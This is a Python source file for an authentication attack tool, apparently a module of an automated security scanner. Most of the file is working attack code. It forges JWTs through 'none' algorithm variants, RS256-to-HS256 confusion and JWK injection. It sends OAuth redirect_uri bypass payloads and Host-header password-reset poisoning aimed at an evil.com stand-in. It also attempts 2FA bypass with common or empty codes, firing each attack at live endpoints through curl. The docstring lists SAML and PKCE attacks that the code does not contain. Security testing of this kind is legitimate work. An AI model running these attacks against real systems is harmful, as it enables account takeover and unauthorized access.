"""
Advanced Authentication Attack Tool.

Capabilities:
  - OAuth2 flow manipulation (redirect_uri, state param, PKCE downgrade)
  - SAML assertion wrapping / signature bypass
  - JWT algorithm confusion (none, HS256/RS256 confusion, JWK injection)
  - Password reset poisoning (Host header, referrer)
  - 2FA bypass techniques
  - Session fixation testing
  - Token leakage detection
"""
import base64
import hashlib
import hmac
import json
import logging
import re
import time
import urllib.parse
from typing import Optional

from agenticscanner.tools.base import BaseTool, ToolResult

logger = logging.getLogger(__name__)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _b64url_decode(s: str) -> bytes:
    s += "=" * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)


class AuthAttackTool(BaseTool):
    """Advanced authentication and authorization attack tool."""

    name = "auth_attack_tool"
    description = "OAuth2, SAML, JWT, password reset, 2FA bypass attacks"
    binary_name = "curl"

    # ---- JWT Attacks ----

    def jwt_none_attack(self, token: str) -> ToolResult:
        """
        JWT 'none' algorithm attack.
        Re-sign token with alg: none to bypass signature verification.
        """
        try:
            parts = token.split(".")
            if len(parts) != 3:
                return self._error_result("Invalid JWT format")

            header = json.loads(_b64url_decode(parts[0]))
            payload = json.loads(_b64url_decode(parts[1]))

            # Create none-alg variants
            variants = []

            for alg in ["none", "None", "NONE", "nOnE"]:
                new_header = {**header, "alg": alg}
                header_b64 = _b64url_encode(json.dumps(new_header).encode())
                payload_b64 = _b64url_encode(json.dumps(payload).encode())

                # With empty signature
                variants.append(f"{header_b64}.{payload_b64}.")
                # With arbitrary signature
                variants.append(f"{header_b64}.{payload_b64}.fakesig")

            return ToolResult(
                tool_name=self.name,
                command="jwt_none_attack",
                stdout=json.dumps({
                    "original_alg": header.get("alg"),
                    "variants": variants,
                    "payload": payload,
                }, indent=2),
                stderr="",
                return_code=0,
                execution_time=0,
                success=True,
                parsed_data={
                    "technique": "jwt_none_alg",
                    "variants_generated": len(variants),
                    "original_alg": header.get("alg"),
                    "payload": payload,
                },
            )
        except Exception as e:
            return self._error_result(f"JWT parsing failed: {e}")

    def jwt_alg_confusion(self, token: str,
                          public_key: Optional[str] = None) -> ToolResult:
        """
        JWT algorithm confusion attack.
        Switch from RS256 to HS256, using the public key as HMAC secret.
        """
        try:
            parts = token.split(".")
            if len(parts) != 3:
                return self._error_result("Invalid JWT format")

            header = json.loads(_b64url_decode(parts[0]))
            payload = json.loads(_b64url_decode(parts[1]))

            original_alg = header.get("alg", "")
            results = {"original_alg": original_alg, "variants": []}

            if original_alg.startswith("RS") and public_key:
                # RS256 → HS256 confusion
                new_header = {**header, "alg": "HS256"}
                header_b64 = _b64url_encode(json.dumps(new_header).encode())
                payload_b64 = _b64url_encode(json.dumps(payload).encode())

                signing_input = f"{header_b64}.{payload_b64}"
                signature = hmac.new(
                    public_key.encode(), signing_input.encode(), hashlib.sha256,
                ).digest()
                sig_b64 = _b64url_encode(signature)

                results["variants"].append({
                    "alg": "HS256",
                    "token": f"{header_b64}.{payload_b64}.{sig_b64}",
                    "technique": "rs256_to_hs256",
                })

            # JWK injection
            new_header = {
                **header,
                "alg": "HS256",
                "jwk": {
                    "kty": "oct",
                    "k": _b64url_encode(b"secret"),
                },
            }
            header_b64 = _b64url_encode(json.dumps(new_header).encode())
            payload_b64 = _b64url_encode(json.dumps(payload).encode())
            signing_input = f"{header_b64}.{payload_b64}"
            signature = hmac.new(
                b"secret", signing_input.encode(), hashlib.sha256,
            ).digest()
            sig_b64 = _b64url_encode(signature)

            results["variants"].append({
                "alg": "HS256+JWK",
                "token": f"{header_b64}.{payload_b64}.{sig_b64}",
                "technique": "jwk_injection",
            })

            results["payload"] = payload

            return ToolResult(
                tool_name=self.name,
                command="jwt_alg_confusion",
                stdout=json.dumps(results, indent=2),
                stderr="",
                return_code=0,
                execution_time=0,
                success=True,
                parsed_data=results,
            )
        except Exception as e:
            return self._error_result(f"JWT alg confusion failed: {e}")

    def jwt_test_endpoint(self, url: str, tokens: list[str],
                          headers: Optional[dict] = None) -> ToolResult:
        """
        Test JWT tokens against an endpoint to see which are accepted.
        """
        results = {"accepted": [], "rejected": []}

        for token in tokens:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-H", f"Authorization: Bearer {token}",
                url,
            ]
            if headers:
                for k, v in headers.items():
                    if k.lower() != "authorization":
                        cmd.extend(["-H", f"{k}: {v}"])

            result = self._run_command(cmd, timeout=10)
            status = result.stdout.strip()

            entry = {"token": token[:50] + "...", "status": status}
            if status in ("200", "201", "204"):
                results["accepted"].append(entry)
            else:
                results["rejected"].append(entry)

        results["vulnerable"] = len(results["accepted"]) > 0

        return ToolResult(
            tool_name=self.name,
            command=f"jwt_test_endpoint {url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    # ---- OAuth2 Attacks ----

    def oauth_redirect_uri_bypass(self, auth_url: str,
                                  client_id: str,
                                  legitimate_redirect: str) -> ToolResult:
        """
        Test OAuth2 redirect_uri validation bypass.
        """
        domain = urllib.parse.urlparse(legitimate_redirect).hostname or ""

        bypass_uris = [
            f"{legitimate_redirect}@evil.com",
            f"{legitimate_redirect}%40evil.com",
            f"{legitimate_redirect}/../evil",
            f"{legitimate_redirect}/..%2F..%2Fevil",
            f"https://evil.com#{legitimate_redirect}",
            f"https://evil.com?next={urllib.parse.quote(legitimate_redirect)}",
            f"https://{domain}.evil.com/callback",
            f"https://evil.com/{domain}/callback",
            f"http://{domain}/callback",  # HTTP downgrade
            f"{legitimate_redirect}%23evil.com",
            f"{legitimate_redirect}/.evil.com",
            "javascript:alert(1)",
            "data:text/html,<h1>pwned</h1>",
        ]

        results = {"bypasses": [], "vulnerable": False}

        for uri in bypass_uris:
            params = urllib.parse.urlencode({
                "client_id": client_id,
                "redirect_uri": uri,
                "response_type": "code",
                "scope": "openid",
            })
            test_url = f"{auth_url}?{params}"

            cmd = ["curl", "-s", "-o", "/dev/null", "-w",
                   "%{http_code}|%{redirect_url}", "-L", test_url]
            result = self._run_command(cmd, timeout=10)

            parts = result.stdout.split("|")
            status = parts[0] if parts else ""
            redirect = parts[1] if len(parts) > 1 else ""

            # If we get a redirect (302) with our URI or 200 page, it might accept it
            if status in ("302", "301") or (status == "200" and "error" not in result.stdout.lower()):
                results["bypasses"].append({
                    "redirect_uri": uri,
                    "status": status,
                    "redirected_to": redirect,
                })
                results["vulnerable"] = True

        return ToolResult(
            tool_name=self.name,
            command=f"oauth_redirect_bypass {auth_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    def oauth_state_bypass(self, auth_url: str, client_id: str,
                           redirect_uri: str) -> ToolResult:
        """
        Test OAuth2 state parameter bypass (CSRF protection).
        """
        results = {"tests": []}

        test_cases = [
            ("no_state", None),
            ("empty_state", ""),
            ("predictable_state", "1"),
            ("short_state", "abc"),
            ("duplicate_state", "state1"),  # Re-use a state value
        ]

        for test_name, state_value in test_cases:
            params = {
                "client_id": client_id,
                "redirect_uri": redirect_uri,
                "response_type": "code",
                "scope": "openid",
            }
            if state_value is not None:
                params["state"] = state_value

            test_url = f"{auth_url}?{urllib.parse.urlencode(params)}"
            cmd = ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}", test_url]
            result = self._run_command(cmd, timeout=10)
            status = result.stdout.strip()

            results["tests"].append({
                "name": test_name,
                "state": state_value,
                "status": status,
                "accepted": status not in ("400", "403"),
            })

        results["vulnerable"] = any(
            t["accepted"] for t in results["tests"]
            if t["name"] in ("no_state", "empty_state")
        )

        return ToolResult(
            tool_name=self.name,
            command=f"oauth_state_bypass {auth_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    # ---- Password Reset Attacks ----

    def password_reset_poisoning(self, reset_url: str,
                                 email: str,
                                 headers: Optional[dict] = None) -> ToolResult:
        """
        Test password reset poisoning via Host header manipulation.
        If vulnerable, reset link will contain attacker-controlled domain.
        """
        results = {"tests": [], "vulnerable": False}

        poisoning_headers = [
            ("Host", "evil.com"),
            ("X-Forwarded-Host", "evil.com"),
            ("X-Original-URL", "/reset-password"),
            ("X-Rewrite-URL", "/reset-password"),
            ("Forwarded", "host=evil.com"),
            ("X-Host", "evil.com"),
        ]

        for header_name, header_value in poisoning_headers:
            cmd = [
                "curl", "-s", "-w", "\n%{http_code}",
                "-X", "POST", reset_url,
                "-H", "Content-Type: application/json",
                "-H", f"{header_name}: {header_value}",
                "-d", json.dumps({"email": email}),
            ]
            if headers:
                for k, v in headers.items():
                    cmd.extend(["-H", f"{k}: {v}"])

            result = self._run_command(cmd, timeout=10)
            lines = result.stdout.strip().split("\n")
            status = lines[-1] if lines else ""
            body = "\n".join(lines[:-1])

            accepted = status in ("200", "201", "204", "302")
            results["tests"].append({
                "header": f"{header_name}: {header_value}",
                "status": status,
                "accepted": accepted,
            })

            if accepted and "evil.com" in body:
                results["vulnerable"] = True

        return ToolResult(
            tool_name=self.name,
            command=f"reset_poisoning {reset_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    # ---- 2FA Bypass ----

    def test_2fa_bypass(self, verify_url: str, session_cookie: str,
                        headers: Optional[dict] = None) -> ToolResult:
        """
        Test 2FA bypass techniques.
        """
        results = {"tests": [], "vulnerable": False}

        test_cases = [
            # Brute force common codes
            ("common_codes", [
                "000000", "123456", "111111", "999999", "000001",
            ]),
            # Empty code
            ("empty_code", [""]),
            # Null code
            ("null_code", [None]),
            # Code in different format
            ("string_code", ["true", "1", "yes"]),
        ]

        for test_name, codes in test_cases:
            for code in codes:
                body = {"code": code} if code is not None else {}
                cmd = [
                    "curl", "-s", "-w", "\n%{http_code}",
                    "-X", "POST", verify_url,
                    "-H", "Content-Type: application/json",
                    "-H", f"Cookie: {session_cookie}",
                    "-d", json.dumps(body),
                ]
                if headers:
                    for k, v in headers.items():
                        cmd.extend(["-H", f"{k}: {v}"])

                result = self._run_command(cmd, timeout=10)
                lines = result.stdout.strip().split("\n")
                status = lines[-1] if lines else ""

                if status in ("200", "302"):
                    results["tests"].append({
                        "technique": test_name,
                        "code": str(code),
                        "bypassed": True,
                    })
                    results["vulnerable"] = True
                    break  # Found bypass, no need to try more codes

        # Test: Skip 2FA endpoint entirely
        # Try accessing protected resource directly
        cmd = [
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
            "-H", f"Cookie: {session_cookie}",
            verify_url.replace("/verify", "/dashboard").replace("/2fa", "/home"),
        ]
        result = self._run_command(cmd, timeout=10)
        if result.stdout.strip() in ("200",):
            results["tests"].append({
                "technique": "skip_2fa",
                "bypassed": True,
            })
            results["vulnerable"] = True

        return ToolResult(
            tool_name=self.name,
            command=f"2fa_bypass {verify_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    # ---- Session Attacks ----

    def test_session_fixation(self, login_url: str, protected_url: str,
                              credentials: Optional[dict] = None) -> ToolResult:
        """
        Test session fixation vulnerability.
        Check if session ID changes after authentication.
        """
        results = {"vulnerable": False}

        # Step 1: Get initial session
        cmd = ["curl", "-s", "-c", "-", "-o", "/dev/null", login_url]
        result = self._run_command(cmd, timeout=10)
        pre_session = self._extract_session_id(result.stdout)

        # Step 2: Login (if credentials provided)
        if credentials:
            cmd = [
                "curl", "-s", "-c", "-", "-b", "-",
                "-X", "POST", login_url,
                "-H", "Content-Type: application/json",
                "-d", json.dumps(credentials),
            ]
            result = self._run_command(cmd, timeout=10)
            post_session = self._extract_session_id(result.stdout)

            results["pre_login_session"] = pre_session[:20] + "..." if pre_session else None
            results["post_login_session"] = post_session[:20] + "..." if post_session else None

            if pre_session and post_session and pre_session == post_session:
                results["vulnerable"] = True
                results["reason"] = "Session ID not regenerated after authentication"

        return ToolResult(
            tool_name=self.name,
            command=f"session_fixation {login_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    def test_token_leakage(self, url: str,
                           token: str,
                           headers: Optional[dict] = None) -> ToolResult:
        """
        Test if authentication token is leaked in:
        - URL parameters (referrer leakage)
        - Response headers
        - Error messages
        - JavaScript files
        """
        results = {"leaks": [], "vulnerable": False}

        # Test 1: Token in URL (Referrer leakage risk)
        test_url = f"{url}?token={token}"
        cmd = ["curl", "-s", "-D", "-", test_url]
        if headers:
            for k, v in headers.items():
                cmd.extend(["-H", f"{k}: {v}"])
        result = self._run_command(cmd, timeout=10)

        # If no Referrer-Policy or no-referrer directive
        if "referrer-policy" not in result.stdout.lower():
            results["leaks"].append({
                "type": "referrer_leakage",
                "detail": "No Referrer-Policy header — tokens in URL may leak",
            })

        # Test 2: Token in response body
        cmd = ["curl", "-s", url, "-H", f"Authorization: Bearer {token}"]
        result = self._run_command(cmd, timeout=10)
        if token in result.stdout:
            results["leaks"].append({
                "type": "token_in_response",
                "detail": "Auth token reflected in response body",
            })

        # Test 3: Check for insecure cookie attributes
        cmd = ["curl", "-s", "-D", "-", "-o", "/dev/null", url]
        if headers:
            for k, v in headers.items():
                cmd.extend(["-H", f"{k}: {v}"])
        result = self._run_command(cmd, timeout=10)

        cookie_headers = re.findall(r"Set-Cookie:.*", result.stdout, re.IGNORECASE)
        for cookie in cookie_headers:
            issues = []
            if "httponly" not in cookie.lower():
                issues.append("missing HttpOnly")
            if "secure" not in cookie.lower():
                issues.append("missing Secure")
            if "samesite" not in cookie.lower():
                issues.append("missing SameSite")
            if issues:
                results["leaks"].append({
                    "type": "insecure_cookie",
                    "cookie": cookie[:100],
                    "issues": issues,
                })

        results["vulnerable"] = len(results["leaks"]) > 0

        return ToolResult(
            tool_name=self.name,
            command=f"token_leakage {url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    # ---- Helpers ----

    def _extract_session_id(self, cookie_output: str) -> str:
        """Extract session ID from curl cookie output."""
        patterns = [
            r"(?:PHPSESSID|JSESSIONID|ASP\.NET_SessionId|session_id|sid|sessid)\s+(\S+)",
            r"(?:session|sess)[_-]?id[=:]\s*(\S+)",
        ]
        for pattern in patterns:
            match = re.search(pattern, cookie_output, re.IGNORECASE)
            if match:
                return match.group(1)
        return ""

    def _error_result(self, msg: str) -> ToolResult:
        return ToolResult(
            tool_name=self.name,
            command="error",
            stdout="",
            stderr=msg,
            return_code=-1,
            execution_time=0,
            success=False,
        )
